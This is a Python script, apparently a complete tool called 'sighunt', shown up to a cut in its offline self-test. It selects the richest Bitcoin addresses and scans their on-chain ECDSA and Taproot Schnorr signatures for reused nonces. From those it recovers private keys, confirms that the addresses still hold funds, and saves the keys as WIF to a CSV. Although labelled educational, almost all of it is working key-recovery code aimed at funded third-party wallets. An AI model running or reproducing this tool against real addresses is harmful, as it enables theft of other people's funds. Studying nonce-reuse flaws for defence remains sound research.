# -*- coding: utf-8 -*-
"""
sighunt.py — 比特币链上签名情报管线（教学/研究用途）

检测"签名使用错误"导致的私钥泄漏：同一公钥的两笔签名若复用了 nonce
（ECDSA / BIP-340 Schnorr 都表现为 r 相同），私钥可以当场算出：
    ECDSA:    k = (z1 - z2) / (s1 - s2) ;  d = (s1*k - z1) / r   (mod N)
    Schnorr:  s = k + e*d => d = (s1 - s2) / (e1 - e2)           (mod N)
Schnorr 方向（Taproot，2021 才上线）几乎没人扫过，是本管线的重点。

流程：
    目标地址（--top 扫 dump.tsv.gz 大顶堆选余额最高 N 个 / --addresses 文件）
      -> Esplora 双源拉地址交易（/address/{addr}/txs 分页，每 host 限速 0.3s）
      -> 逐笔取 /tx/{txid}/hex，Transaction.parse 后按 prevout 类型提取签名
         （P2PKH/P2PK/P2WPKH/P2SH-P2WPKH/P2SH 多签/P2TR key-path/其他尽力）
      -> 按 (scheme, pubkey) 分组找重复 r -> 恢复私钥并链上公钥验证
      -> 恢复出的私钥派生 5 类地址键查本地 FundedDB -> 库命中查实时余额
      -> 全部写 sighunt_hits.csv（13 列，复用 keyhunt 的 HitRecorder）

附带产物：
    sighunt_findings.jsonl  短 nonce（r 位长 <= 128）线索，不做格攻击只记录
    sighunt_sigs.tsv        --save-sigs 时落盘全部提取的签名
    sighunt_state.json      断点续跑（已处理地址下标）

==============================================================================
重要说明：本工具仅用于教学/研究。重复 nonce 是真实的 history 级漏洞
（2013 年 Android SecureRandom 事件即因此丢币），但在现代钱包上极罕见。
==============================================================================

用法：
    python sighunt.py --top 5000              # 扫余额 top5000 地址
    python sighunt.py --addresses addrs.txt   # 指定地址（每行一个）
    python sighunt.py --selftest              # 离线自检
    python sighunt.py --max-txs 100 --report-interval 10
"""

import argparse
import gzip
import heapq
import json
import os
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime

from btc_key import (
    N, scalar_mult, private_to_public_key, private_to_xonly_pubkey,
    private_key_to_wif, hash160, hash256, tagged_hash, mod_inv,
    der_decode_signature, schnorr_verify, decode_address,
    p2pkh_address, Transaction, SIGHASH_ALL, SIGHASH_DEFAULT,
)
from keyhunt import (
    BalanceChecker, FundedDB, HitRecorder, make_hit_row,
    derive_address_keys, address_from_key, load_state, save_state,
    disable_console_quickedit, DUMP_GZ,
)

STATE_FILE = "sighunt_state.json"
HITS_CSV = "sighunt_hits.csv"
FINDINGS_JSONL = "sighunt_findings.jsonl"
SIGS_TSV = "sighunt_sigs.tsv"
SHORT_NONCE_MAX_BITS = 128  # r 位长 <= 128 记为短 nonce 线索


# ----------------------------------------------------------------------
# Esplora 双源客户端（blockstream.info 主 / mempool.space 备）
# 参考 keyhunt.BalanceChecker 的节流模式：每 host 最小间隔 + 轮询 + 指数退避
# ----------------------------------------------------------------------
class EsploraClient:
    BASES = ("https://blockstream.info/api", "https://mempool.space/api")

    def __init__(self, min_interval: float = 0.3, retries: int = 3, timeout: int = 20):
        self.min_interval = min_interval      # 每个 host 的最小请求间隔（秒）
        self.retries = retries                # 单请求最大尝试次数（跨源轮换）
        self.timeout = timeout
        self._last = {b: 0.0 for b in self.BASES}
        self._next = 0                        # 轮询游标
        self.query_count = 0
        self.error_count = 0

    def _throttle(self, base: str):
        wait = self.min_interval - (time.time() - self._last[base])
        if wait > 0:
            time.sleep(wait)
        self._last[base] = time.time()

    def _get(self, path: str) -> bytes:
        """GET base+path，失败换源 + 指数退避，最多 retries 次。"""
        last_err = None
        for attempt in range(self.retries):
            base = self.BASES[self._next % len(self.BASES)]
            self._next += 1
            try:
                self._throttle(base)
                req = urllib.request.Request(
                    base + path, headers={"User-Agent": "sighunt-edu/1.0"})
                with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                    data = resp.read()
                self.query_count += 1
                return data
            except (urllib.error.URLError, urllib.error.HTTPError,
                    TimeoutError, OSError) as e:
                last_err = e
                self.error_count += 1
                time.sleep(min(2 ** attempt, 8))  # 指数退避后换源重试
        raise RuntimeError(f"Esplora 请求失败 {path}: {last_err}")

    def get_json(self, path: str):
        return json.loads(self._get(path).decode("utf-8"))

    def tx_hex(self, txid: str) -> str:
        return self._get(f"/tx/{txid}/hex").decode("ascii").strip()

    def address_txs(self, addr: str, max_txs: int):
        """地址交易摘要列表（vin[].prevout 含 scriptpubkey/value）。
        首页 /address/{addr}/txs（最多 50 笔），之后用
        /address/{addr}/txs/chain/{last_seen_txid} 分页，直到 max_txs 或没有更多。"""
        out = []
        page = self.get_json(f"/address/{addr}/txs")
        out.extend(page)
        while page and len(out) < max_txs:
            page = self.get_json(f"/address/{addr}/txs/chain/{page[-1]['txid']}")
            out.extend(page)
        return out[:max_txs]


# ----------------------------------------------------------------------
# 目标地址选择：dump.tsv.gz 大顶堆取余额 top-N
# ----------------------------------------------------------------------
def top_n_heap(items, n: int):
    """从可迭代的 (balance:int, addr:str) 中选出余额最高的前 n 个地址（降序）。
    用小顶堆（堆顶是当前第 n 大），内存 O(n)。seq 做平局 tiebreaker 保证可比。"""
    heap = []
    for seq, (bal, addr) in enumerate(items):
        item = (bal, seq, addr)
        if len(heap) < n:
            heapq.heappush(heap, item)
        elif bal > heap[0][0]:
            heapq.heapreplace(heap, item)
    return [a for _, _, a in sorted(heap, key=lambda t: (-t[0], t[1]))]


def select_top_addresses(n: int, dump_gz: str = DUMP_GZ):
    """流式扫 blockchair dump（gzip，'address\\tbalance_sat'，首行表头），
    返回余额最高的 n 个地址。"""
    def rows():
        with gzip.open(dump_gz, "rt", encoding="ascii", errors="replace") as f:
            for line in f:
                parts = line.rstrip("\n").split("\t")
                if len(parts) != 2 or not parts[1].isdigit():
                    continue  # 表头或脏行
                yield int(parts[1]), parts[0]
    t0 = time.time()
    print(f"[OK] 扫描地址库 dump 选余额 top {n}: {dump_gz} ...")
    addrs = top_n_heap(rows(), n)
    print(f"[OK] 选出 {len(addrs)} 个地址，耗时 {time.time() - t0:.0f}s")
    return addrs


def load_addresses_file(path: str):
    """每行一个地址（空行/# 注释跳过）。"""
    addrs = []
    with open(path, "r", encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#"):
                addrs.append(line)
    return addrs


# ----------------------------------------------------------------------
# 脚本解析工具
# ----------------------------------------------------------------------
def script_pushes(script: bytes):
    """把脚本拆成 [(opcode, data)]；非 push 操作码 data=None。截断脚本容错返回。"""
    out = []
    i = 0
    n = len(script)
    while i < n:
        op = script[i]
        i += 1
        if op <= 75:
            out.append((op, script[i:i + op]))
            i += op
        elif op == 0x4C and i < n:      # OP_PUSHDATA1
            ln = script[i]
            i += 1
            out.append((op, script[i:i + ln]))
            i += ln
        elif op == 0x4D and i + 2 <= n:  # OP_PUSHDATA2
            ln = int.from_bytes(script[i:i + 2], "little")
            i += 2
            out.append((op, script[i:i + ln]))
            i += ln
        else:
            out.append((op, None))
    return out


def classify_script(spk: bytes) -> str:
    """prevout scriptPubKey -> 类型名。"""
    if len(spk) == 25 and spk[:3] == b"\x76\xa9\x14" and spk[-2:] == b"\x88\xac":
        return "p2pkh"
    if len(spk) == 23 and spk[:2] == b"\xa9\x14" and spk[-1:] == b"\x87":
        return "p2sh"
    if len(spk) == 22 and spk[:2] == b"\x00\x14":
        return "p2wpkh"
    if len(spk) == 34 and spk[:2] == b"\x00\x20":
        return "p2wsh"
    if len(spk) == 34 and spk[:2] == b"\x51\x20":
        return "p2tr"
    if len(spk) in (35, 67) and spk[0] in (33, 65) and spk[-1:] == b"\xac":
        return "p2pk"
    return "unknown"


def _parse_der_sig(data: bytes):
    """签名 push（DER + 1 字节 sighash 类型）-> (r, s, sighash_type)，失败 None。"""
    if len(data) < 9:
        return None
    try:
        r, s = der_decode_signature(data[:-1])
    except ValueError:
        return None
    return r, s, data[-1]


# sighash 计算的安全包装：不支持的 sighash 类型（非 ALL）等返回 None，
# 该签名仍参与"同 r 同 pubkey"粗筛，只是无法恢复私钥
def _z_legacy(tx, idx, script, sighash_type):
    try:
        return tx.sighash_legacy(idx, script, sighash_type)
    except Exception:
        return None


def _z_segwit(tx, idx, script_code, amount, sighash_type):
    try:
        return tx.sighash_segwit_v0(idx, script_code, amount, sighash_type)
    except Exception:
        return None


def _z_taproot(tx, idx, amounts, spks, hash_type):
    try:
        return tx.sighash_taproot(idx, amounts, spks, hash_type)
    except Exception:
        return None


# ----------------------------------------------------------------------
# 签名提取：对每个输入按 prevout 类型分派
# ----------------------------------------------------------------------
def extract_signatures(tx: "Transaction", prevouts, addr: str):
    """从交易提取全部签名记录。

    prevouts: 与 tx.inputs 一一对应的 {"script_pubkey": bytes, "value": int}
              或 None（coinbase / 数据缺失）。
    返回 [dict(scheme, pubkey_hex, r, s, z, sighash_type, txid, input_idx, addr)]。
    scheme: "ecdsa" | "schnorr"；z 为 32 字节消息哈希（算不出为 None）。
    """
    txid = tx.txid()
    recs = []

    def mk(scheme, pubkey_hex, r, s, z, sht, idx):
        recs.append({"scheme": scheme, "pubkey_hex": pubkey_hex, "r": r, "s": s,
                     "z": z, "sighash_type": sht, "txid": txid,
                     "input_idx": idx, "addr": addr})

    # taproot sighash 需要所有输入的 amounts / script_pubkeys
    amounts = [p["value"] if p else 0 for p in prevouts]
    spks = [p["script_pubkey"] if p else b"" for p in prevouts]

    for i, txin in enumerate(tx.inputs):
        prev = prevouts[i] if i < len(prevouts) else None
        if prev is None:
            continue
        spk = prev["script_pubkey"]
        stype = classify_script(spk)
        wit = tx.witnesses[i] if i < len(tx.witnesses) else []
        try:
            if stype == "p2pkh":
                # scriptSig: <sig> <pubkey>
                pushes = [d for _, d in script_pushes(txin.script_sig) if d]
                if len(pushes) >= 2 and len(pushes[1]) in (33, 65):
                    sig = _parse_der_sig(pushes[0])
                    if sig:
                        r, s, sht = sig
                        mk("ecdsa", pushes[1].hex(), r, s,
                           _z_legacy(tx, i, spk, sht), sht, i)

            elif stype == "p2pk":
                # 老公钥裸奔：scriptSig 只有签名，pubkey 在 prevout 脚本里
                pushes = [d for _, d in script_pushes(txin.script_sig) if d]
                pub = spk[1:-1]
                if pushes and len(pub) in (33, 65):
                    sig = _parse_der_sig(pushes[0])
                    if sig:
                        r, s, sht = sig
                        mk("ecdsa", pub.hex(), r, s,
                           _z_legacy(tx, i, spk, sht), sht, i)

            elif stype == "p2wpkh":
                # witness: [sig, pubkey]
                if len(wit) >= 2 and len(wit[1]) in (33, 65):
                    sig = _parse_der_sig(wit[0])
                    if sig:
                        r, s, sht = sig
                        script_code = b"\x76\xa9\x14" + hash160(wit[1]) + b"\x88\xac"
                        mk("ecdsa", wit[1].hex(), r, s,
                           _z_segwit(tx, i, script_code, prev["value"], sht), sht, i)

            elif stype == "p2sh":
                pushes = [d for _, d in script_pushes(txin.script_sig) if d]
                if pushes and len(pushes[-1]) == 22 and pushes[-1][:2] == b"\x00\x14":
                    # P2SH-P2WPKH：redeem script = 0014{hash160}，签名在 witness
                    if len(wit) >= 2 and len(wit[1]) in (33, 65):
                        sig = _parse_der_sig(wit[0])
                        if sig:
                            r, s, sht = sig
                            script_code = b"\x76\xa9\x14" + hash160(wit[1]) + b"\x88\xac"
                            mk("ecdsa", wit[1].hex(), r, s,
                               _z_segwit(tx, i, script_code, prev["value"], sht), sht, i)
                elif len(pushes) >= 2:
                    # P2SH 多签：scriptSig = OP_0 <sig1>...<sigM> <redeem>
                    # （OP_0 的数据是 b"" 已被过滤）。签名顺序与 redeem 中公钥顺序一致，
                    # 数量相等时按位置配对，否则 pubkey 留空只参与粗筛。
                    redeem = pushes[-1]
                    pubs = [d for _, d in script_pushes(redeem) if d and len(d) in (33, 65)]
                    sigs = [_parse_der_sig(p) for p in pushes[:-1]]
                    positional = len(pubs) == len(sigs)
                    for j, sig in enumerate(sigs):
                        if not sig:
                            continue
                        r, s, sht = sig
                        mk("ecdsa", pubs[j].hex() if positional else "", r, s,
                           _z_legacy(tx, i, redeem, sht), sht, i)

            elif stype == "p2tr":
                # key-path：witness[0] = 64B schnorr 签名（或 65B 带 sighash 字节）
                if wit and len(wit[0]) in (64, 65):
                    sig = wit[0]
                    ht = sig[64] if len(sig) == 65 else SIGHASH_DEFAULT
                    r = int.from_bytes(sig[:32], "big")
                    s = int.from_bytes(sig[32:64], "big")
                    xonly = spk[2:34]  # prevout 的 x-only 输出公钥（tweaked）
                    mk("schnorr", xonly.hex(), r, s,
                       _z_taproot(tx, i, amounts, spks, ht), ht, i)

            else:
                # P2WSH 复杂 witness 等：尽力扫 DER 签名对，z=None 只参与粗筛
                blobs = list(wit) + [d for _, d in script_pushes(txin.script_sig) if d]
                for b in blobs:
                    sig = _parse_der_sig(b)
                    if sig:
                        r, s, sht = sig
                        mk("ecdsa", "", r, s, None, sht, i)
        except Exception:
            continue  # 单个输入解析失败不影响整笔交易
    return recs


# ----------------------------------------------------------------------
# 重复 r 检测与私钥恢复
# ----------------------------------------------------------------------
class SignatureIndex:
    """全局 (scheme, pubkey_hex, r) -> 首条记录。
    同组内 r 相同且 s 不同 -> 返回首条记录作为重复-r 候选。
    按 pubkey_hex 分组天然覆盖"同 pubkey 压缩/未压缩两个地址"的跨地址场景。"""

    def __init__(self):
        self.seen = {}
        self.count = 0

    def add(self, rec: dict):
        self.count += 1
        key = (rec["scheme"], rec["pubkey_hex"], rec["r"])
        old = self.seen.get(key)
        if old is None:
            self.seen[key] = rec
            return None
        if old["s"] != rec["s"]:
            return old  # 候选命中：old 与 rec 构成 dup-r 对
        return None


def recover_ecdsa_dup_r(r: int, s1: int, z1: bytes, s2: int, z2: bytes):
    """ECDSA 重复 r 恢复私钥候选列表（z 为 32 字节消息哈希）。

    r 相同有两种成因，都试：
      情形 A：同一 nonce k   -> k=(z1-z2)/(s1-s2)
      情形 B：k2 = N - k1   -> k1=(z1-z2)/(s1+s2)（R 与 -R 的 x 坐标相同；
              -s2*k1 = z2 + d*r 与 s1*k1 = z1 + d*r 相减即得）
    两种情况都有 d = (s1*k - z1)/r。
    """
    z1i, z2i = int.from_bytes(z1, "big"), int.from_bytes(z2, "big")
    rinv = mod_inv(r, N)
    cands = []
    ds = (s1 - s2) % N
    if ds:
        k = (z1i - z2i) % N * mod_inv(ds, N) % N
        cands.append((s1 * k - z1i) % N * rinv % N)
    ss = (s1 + s2) % N
    if ss:
        k = (z1i - z2i) % N * mod_inv(ss, N) % N
        cands.append((s1 * k - z1i) % N * rinv % N)
    return [d for d in dict.fromkeys(cands) if 0 < d < N]


def recover_schnorr_dup_r(r_bytes: bytes, s1: int, z1: bytes,
                          s2: int, z2: bytes, xonly_pubkey: bytes):
    """BIP-340 Schnorr 重复 r 恢复私钥（z 为 32 字节 sighash）。

    s = k + e*d，e = H_BIP0340/challenge(r || pubkey || z)。同 r 则：
      情形 A（同 k）：d = (s1-s2)/(e1-e2)
      情形 B（k2 = N-k1）：d = (s1+s2)/(e1+e2)
    BIP-340 验签只认偶数 y 公钥，故若候选 d 的公钥 y 为奇数则取 N-d 修正；
    最终验证：d 的 x-only 公钥 == prevout 的输出公钥（注意这是 tweaked 后的
    输出密钥 Q 的私钥，能直接控制该 UTXO，但再 tweak 一次才是地址派生语义）。
    """
    e1 = int.from_bytes(tagged_hash("BIP0340/challenge", r_bytes + xonly_pubkey + z1), "big") % N
    e2 = int.from_bytes(tagged_hash("BIP0340/challenge", r_bytes + xonly_pubkey + z2), "big") % N
    cands = []
    de = (e1 - e2) % N
    if de:
        cands.append((s1 - s2) % N * mod_inv(de, N) % N)
    se = (e1 + e2) % N
    if se:
        cands.append((s1 + s2) % N * mod_inv(se, N) % N)
    for d in dict.fromkeys(cands):
        if not (0 < d < N):
            continue
        pt = scalar_mult(d)
        if pt[1] & 1:  # y 为奇数 -> 取 N-d（同一 x-only 公钥）
            d = N - d
            pt = scalar_mult(d)
        if pt[0].to_bytes(32, "big") == xonly_pubkey:
            return d
    return None


def attempt_recovery(old: dict, new: dict):
    """一对 dup-r 签名 -> (d, note) 或 None。恢复结果必须用公钥验证。"""
    if old["z"] is None or new["z"] is None:
        return None  # z 算不出（非 SIGHASH_ALL 等）无法恢复
    r_bytes = old["r"].to_bytes(32, "big")
    if old["scheme"] == "ecdsa":
        pub = bytes.fromhex(old["pubkey_hex"]) if old["pubkey_hex"] else None
        for d in recover_ecdsa_dup_r(old["r"], old["s"], old["z"],
                                     new["s"], new["z"]):
            if pub is None:
                return d, "unverified"  # 多签未配对等无公钥场景
            if (private_to_public_key(d, compressed=True) == pub
                    or private_to_public_key(d, compressed=False) == pub):
                return d, "verified"
        return None
    # schnorr：pubkey_hex 是 prevout 的 x-only 输出公钥
    d = recover_schnorr_dup_r(r_bytes, old["s"], old["z"], new["s"], new["z"],
                              bytes.fromhex(old["pubkey_hex"]))
    return (d, "verified") if d else None


# ----------------------------------------------------------------------
# 命中处理：恢复的私钥 -> 派生地址键查库 -> 实时余额 -> 写 CSV
# ----------------------------------------------------------------------
def _query_balance_retry(checker: BalanceChecker, addr: str):
    while True:
        try:
            return checker.query(addr)
        except RuntimeError as e:
            print(f"[WARN] 余额确认查询失败: {e}，30 秒后重试...")
            time.sleep(30)


def handle_recovered_key(d: int, scheme: str, src_addr: str, txid: str,
                         note: str, db, checker: BalanceChecker,
                         recorder: HitRecorder) -> int:
    """恢复的私钥：派生 5 类地址键查本地 FundedDB，库命中查实时余额，
    全部写 CSV（余额 0 也记录，extra 加 zero_balance）。返回有效命中数。

    schnorr 恢复出的是 tweaked 输出密钥 Q 的私钥，链上程序是 Q.x 本身
    （不再 tweak），因此额外把 ("p2tr", Q.x) 加入查询键。
    """
    pub_c, pub_u, keys5 = derive_address_keys(d)
    keys = list(keys5)
    if scheme == "schnorr":
        keys.append(("p2tr", private_to_xonly_pubkey(d)))  # Q.x 直接匹配
    matched = [(t, k) for t, k in keys if db is not None and k in db]
    base_extra = f"scheme={scheme} dup_r txid={txid} {note}".strip()

    def hit_dict(addr, addr_type):
        return {"method": f"sig_{scheme}", "extra": base_extra,
                "privkey_hex": f"{d:064x}",
                "wif_compressed": private_key_to_wif(d, True),
                "wif_uncompressed": private_key_to_wif(d, False),
                "pubkey_compressed": pub_c, "pubkey_uncompressed": pub_u,
                "address": addr, "address_type": addr_type}

    if not matched:
        # 本地库未命中（或无库）：仍记录来源地址一行备查
        try:
            atype = decode_address(src_addr)["type"]
        except Exception:
            atype = "unknown"
        hit = hit_dict(src_addr, atype)
        hit["extra"] = base_extra + " no_db_match zero_balance"
        recorder.record(make_hit_row(hit, {"balance_sat": 0, "tx_count": 0}))
        print(f"[WARN] 恢复出私钥但本地库未命中（来源 {src_addr}），已记录备查")
        return 0

    valid = 0
    for addr_type, key in matched:
        addr = address_from_key(addr_type, key)
        info = _query_balance_retry(checker, addr)
        zero = info["balance_sat"] <= 0
        hit = hit_dict(addr, addr_type)
        if zero:
            hit["extra"] = base_extra + " zero_balance"
        recorder.record(make_hit_row(hit, info))
        if zero:
            print(f"[OK] 库命中但实时余额为 0（dump 后已花光）: {addr}，"
                  f"已写入 CSV 备查（extra 含 zero_balance 标记）")
        else:
            valid += 1
            print(f"[HIT] 余额 {info['balance_sat'] / 1e8:.8f} BTC @ {addr}"
                  f" ({addr_type}) | {base_extra} | 已写入 CSV")
    return valid


# ----------------------------------------------------------------------
# findings（短 nonce 线索）
# ----------------------------------------------------------------------
def write_finding(path: str, obj: dict):
    with open(path, "a", encoding="utf-8") as f:
        f.write(json.dumps(obj, ensure_ascii=False) + "\n")


def check_short_nonce(rec: dict, findings_path: str = FINDINGS_JSONL):
    if rec["r"].bit_length() <= SHORT_NONCE_MAX_BITS:
        write_finding(findings_path, {
            "type": "short_nonce", "scheme": rec["scheme"], "addr": rec["addr"],
            "r": f"{rec['r']:064x}", "txid": rec["txid"],
            "input_idx": rec["input_idx"]})


# ----------------------------------------------------------------------
# 扫描主流程
# ----------------------------------------------------------------------
def process_address(addr: str, client: EsploraClient, index: SignatureIndex,
                    max_txs: int, db, checker, recorder, sigs_out,
                    findings_path: str):
    """处理一个地址：拉交易 -> 提取签名 -> 比对 -> 恢复。返回 (签名数, 命中数)。
    每地址处理完即比对并释放该地址签名（index 只留全局去重键）。"""
    n_sigs = 0
    hits = 0
    try:
        summaries = client.address_txs(addr, max_txs)
    except RuntimeError as e:
        print(f"[WARN] 拉取地址交易失败 {addr}: {e}，跳过")
        return 0, 0
    for summ in summaries:
        txid = summ.get("txid", "")
        prevouts = []
        for vin in summ.get("vin", []):
            po = vin.get("prevout")
            if po:
                prevouts.append({"script_pubkey": bytes.fromhex(po["scriptpubkey"]),
                                 "value": po["value"]})
            else:
                prevouts.append(None)
        try:
            tx = Transaction.parse(client.tx_hex(txid))
        except Exception as e:
            print(f"[WARN] 获取/解析交易失败 {txid}: {type(e).__name__}，跳过")
            continue
        for rec in extract_signatures(tx, prevouts, addr):
            n_sigs += 1
            check_short_nonce(rec, findings_path)
            if sigs_out:
                sigs_out.write("\t".join([
                    addr, rec["scheme"], rec["pubkey_hex"],
                    f"{rec['r']:064x}", f"{rec['s']:064x}",
                    (f"{rec['z']:064x}" if isinstance(rec.get('z'), int)
                     else (rec['z'].hex() if isinstance(rec.get('z'), (bytes, bytearray)) else "")),
                    txid, str(rec["input_idx"])]) + "\n")
            old = index.add(rec)
            if old is not None:
                print(f"[HIT] 发现重复 r! scheme={rec['scheme']} "
                      f"pubkey={rec['pubkey_hex'][:16]}... r={rec['r']:064x}")
                got = attempt_recovery(old, rec)
                if got:
                    d, note = got
                    hits += handle_recovered_key(
                        d, rec["scheme"], addr, txid, note, db, checker, recorder)
                else:
                    print("[WARN] dup-r 候选但私钥恢复/验证失败（可能 z 缺失或粗筛误报）")
    return n_sigs, hits


def run_scan(args):
    if args.addresses:
        addrs = load_addresses_file(args.addresses)
    else:
        addrs = select_top_addresses(args.top)
    print(f"[OK] 目标地址 {len(addrs)} 个，每地址最多 {args.max_txs} 笔交易")

    db = FundedDB()
    if db.exists():
        db.open()
        c = db.counts()
        print(f"[OK] 本地余额库就绪: {c.get(20, 0) + c.get(32, 0):,} 条")
    else:
        db = None
        print("[WARN] 本地余额库不存在，恢复私钥后无法预筛（仍记录 CSV）")

    client = EsploraClient(min_interval=0.3)
    checker = BalanceChecker(min_interval=0.3)
    recorder = HitRecorder(HITS_CSV)
    index = SignatureIndex()

    state = load_state(STATE_FILE)  # 注意：load_state 会丢弃 "_" 开头的键
    done = set(state.get("done_idx", []))  # 已处理完的地址下标（普通键名）
    hits_total = int(state.get("hits", 0))
    if done:
        print(f"[OK] 断点续跑：已完成 {len(done)} 个地址")

    sigs_out = None
    if args.save_sigs:
        new_file = not os.path.exists(SIGS_TSV)
        sigs_out = open(SIGS_TSV, "a", encoding="utf-8", newline="")
        if new_file:
            sigs_out.write("addr\tscheme\tpubkey\tr\ts\tz\ttxid\tinput_idx\n")

    t0 = time.time()
    last_report = t0
    processed = len(done)

    def checkpoint():
        state.update({"done_idx": sorted(done), "hits": hits_total,
                      "sigs": index.count, "target": len(addrs)})
        save_state(state, STATE_FILE)

    try:
        for idx, addr in enumerate(addrs):
            if idx in done:
                continue
            n_sigs, hits = process_address(
                addr, client, index, args.max_txs, db, checker, recorder,
                sigs_out, FINDINGS_JSONL)
            hits_total += hits
            done.add(idx)
            processed += 1
            now = time.time()
            if now - last_report >= args.report_interval:
                last_report = now
                checkpoint()
                print(f"[OK] 进度: 地址 {processed}/{len(addrs)} | "
                      f"签名 {index.count} | 命中 {hits_total} | "
                      f"API {client.query_count} 次(错误 {client.error_count}) | "
                      f"已跑 {now - t0:.0f}s")
    except KeyboardInterrupt:
        print("\n[WARN] 收到中断，保存断点后退出...")
    finally:
        checkpoint()
        if sigs_out:
            sigs_out.close()
        if db:
            db.close()
    print(f"[OK] 本轮结束: 地址 {processed}/{len(addrs)} | 签名 {index.count} | "
          f"命中 {hits_total}")


# ----------------------------------------------------------------------
# 离线自检（禁网络）
# ----------------------------------------------------------------------
def selftest():
    print("== sighunt 离线自检 ==")

    # 1) ECDSA 重复-r 泄漏恢复：固定 d、k，两个不同消息手动签名
    d = 0x1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF % N + 1
    k = 0xFEDCBA0987654321FEDCBA0987654321FEDCBA0987654321FEDCBA0987654321 % N + 1
    r = scalar_mult(k)[0] % N
    z1, z2 = hash256(b"message one"), hash256(b"message two")
    ki = mod_inv(k, N)
    s1 = ki * (int.from_bytes(z1, "big") + r * d) % N
    s2 = ki * (int.from_bytes(z2, "big") + r * d) % N
    cands = recover_ecdsa_dup_r(r, s1, z1, s2, z2)
    assert d in cands, "ECDSA 情形 A（同 k）恢复失败"
    # 情形 B：第二笔用 k2 = N - k（r 相同，R 与 -R 的 x 相同）
    k2i = mod_inv(N - k, N)
    s2b = k2i * (int.from_bytes(z2, "big") + r * d) % N
    cands_b = recover_ecdsa_dup_r(r, s1, z1, s2b, z2)
    assert d in cands_b, "ECDSA 情形 B（k2=N-k）恢复失败"
    # 走完整 attempt_recovery 验证路径（含公钥验证）
    pub_hex = private_to_public_key(d, compressed=True).hex()
    old = {"scheme": "ecdsa", "pubkey_hex": pub_hex, "r": r, "s": s1, "z": z1}
    new = {"scheme": "ecdsa", "pubkey_hex": pub_hex, "r": r, "s": s2, "z": z2}
    got = attempt_recovery(old, new)
    assert got and got[0] == d, "ECDSA attempt_recovery 验证失败"
    print("[OK] 1. ECDSA 重复-r 恢复（同 k 与 k2=N-k 两分支 + 公钥验证）")

    # 2) Schnorr 重复-r 泄漏恢复：构造内部公钥 y 为奇数的 d，走 N-d 分支
    d0 = 2
    while not (scalar_mult(d0)[1] & 1):  # 找一个内部公钥 y 为奇数的私钥
        d0 += 1
    d_int = N - d0  # BIP-340 签名前先把私钥规范化为偶数 y 公钥
    px = private_to_xonly_pubkey(d_int)
    k0 = 0xAAAABBBBCCCCDDDDEEEEFFFF0000111122223333444455556666777788889999 % N + 1
    r_pt = scalar_mult(k0)
    kk = N - k0 if r_pt[1] & 1 else k0  # BIP-340 要求 R.y 为偶数
    r_b = r_pt[0].to_bytes(32, "big")
    m1, m2 = hash256(b"taproot msg A"), hash256(b"taproot msg B")
    e1 = int.from_bytes(tagged_hash("BIP0340/challenge", r_b + px + m1), "big") % N
    e2 = int.from_bytes(tagged_hash("BIP0340/challenge", r_b + px + m2), "big") % N
    ss1 = (kk + e1 * d_int) % N
    ss2 = (kk + e2 * d_int) % N
    # 先确认手工构造的签名本身合法
    assert schnorr_verify(m1, px, r_b + ss1.to_bytes(32, "big")), "手工 Schnorr 签名不合法"
    rec_d = recover_schnorr_dup_r(r_b, ss1, m1, ss2, m2, px)
    assert rec_d == d_int, "Schnorr 情形 A 恢复失败"
    # 情形 B：第二笔用 k2 = N - kk（R.y 奇数；恢复逻辑需自行取 N-d 修正）
    ss2b = ((N - kk) + e2 * d_int) % N
    rec_b = recover_schnorr_dup_r(r_b, ss1, m1, ss2b, m2, px)
    assert rec_b == d_int, "Schnorr 情形 B（k2=N-k）恢复失败"
    print("[OK] 2. Schnorr 重复-r 恢复（含奇数 y 内部公钥的 N-d 分支）")

    # 3) 短 nonce 记录逻辑
    tmp_find = "_sighunt_test_findings.jsonl"
    if os.path.exists(tmp_find):
        os.remove(tmp_find)
    fake = {"scheme": "ecdsa", "addr": "1FakeAddr", "r": (1 << 100) + 12345,
            "txid": "ab" * 32, "input_idx": 0}
    check_short_nonce(fake, tmp_find)
    big = dict(fake, r=1 << 200)  # 位长 > 128 不应记录
    check_short_nonce(big, tmp_find)
    with open(tmp_find, "r", encoding="utf-8") as f:
        lines = f.read().strip().splitlines()
    assert len(lines) == 1, "短 nonce 记录条数不对"
    obj = json.loads(lines[0])
    assert obj["type"] == "short_nonce" and obj["scheme"] == "ecdsa" \
        and int(obj["r"], 16) == fake["r"], "短 nonce 记录内容不对"
    os.remove(tmp_find)
    print("[OK] 3. 短 nonce findings 记录（<=128 位才记）")

    # 4) dump top-N 堆选择逻辑（内存小样本）
    sample = [(100, "a1"), (500, "a2"), (300, "a3"), (700, "a4"),
              (200, "a5"), (700, "a6")]  # a4/a6 同余额测稳定性
    assert top_n_heap(sample, 3) == ["a4", "a6", "a2"], "top-N 堆选择错误"
    assert top_n_heap(sample, 10) == ["a4", "a6", "a2", "a3", "a5", "a1"]
    assert top_n_heap(sample, 1) == ["a4"]
    print("[OK] 4. dump top-N 大顶堆选择")

    # 5) 断点 state 保存/加载
    tmp_state = "_sighunt_test_state.json"
    save_state({"done_idx": [3, 7, 42], "hits": 2, "sigs": 99}, tmp_state)
    loaded = load_state(tmp_state)
    assert loaded["done_idx"] == [3, 7, 42] and loaded["hits"] == 2, "state 续跑不对"
    os.remove(tmp_state)
    print("[OK] 5. 断点 state 保存/加载")

    # 6) 交易签名提取：构造 P2PKH 交易并签名，parse 回来提取比对
    d6 = 0x77776666555544443333222211110000FFFFEEEEDDDDCCCCBBBBAAAA99998888 % N + 1
    pub6 = private_to_public_key(d6, compressed=True)
    prev_script = b"\x76\xa9\x14" + hash160(pub6) + b"\x88\xac"
    tx = Transaction()
    tx.add_input("11" * 32, 0)
    tx.add_output(50000, p2pkh_address(pub6))
    tx.sign_p2pkh(0, d6, prev_script, SIGHASH_ALL)
    raw = tx.serialize()
    tx2 = Transaction.parse(raw)
    # 手动从 scriptSig 取期望 r,s（独立于 extract_signatures 的提取路径）
    pushes = [dd for _, dd in script_pushes(tx2.inputs[0].script_sig) if dd]
    exp_r, exp_s, exp_sht = _parse_der_sig(pushes[0])
    assert pushes[1] == pub6, "scriptSig 公钥不对"
    recs = extract_signatures(
        tx2, [{"script_pubkey": prev_script, "value": 100000}], "1TestAddr")
    assert len(recs) == 1, f"提取签名数不对: {len(recs)}"
    rec = recs[0]
    assert rec["scheme"] == "ecdsa" and rec["pubkey_hex"] == pub6.hex()
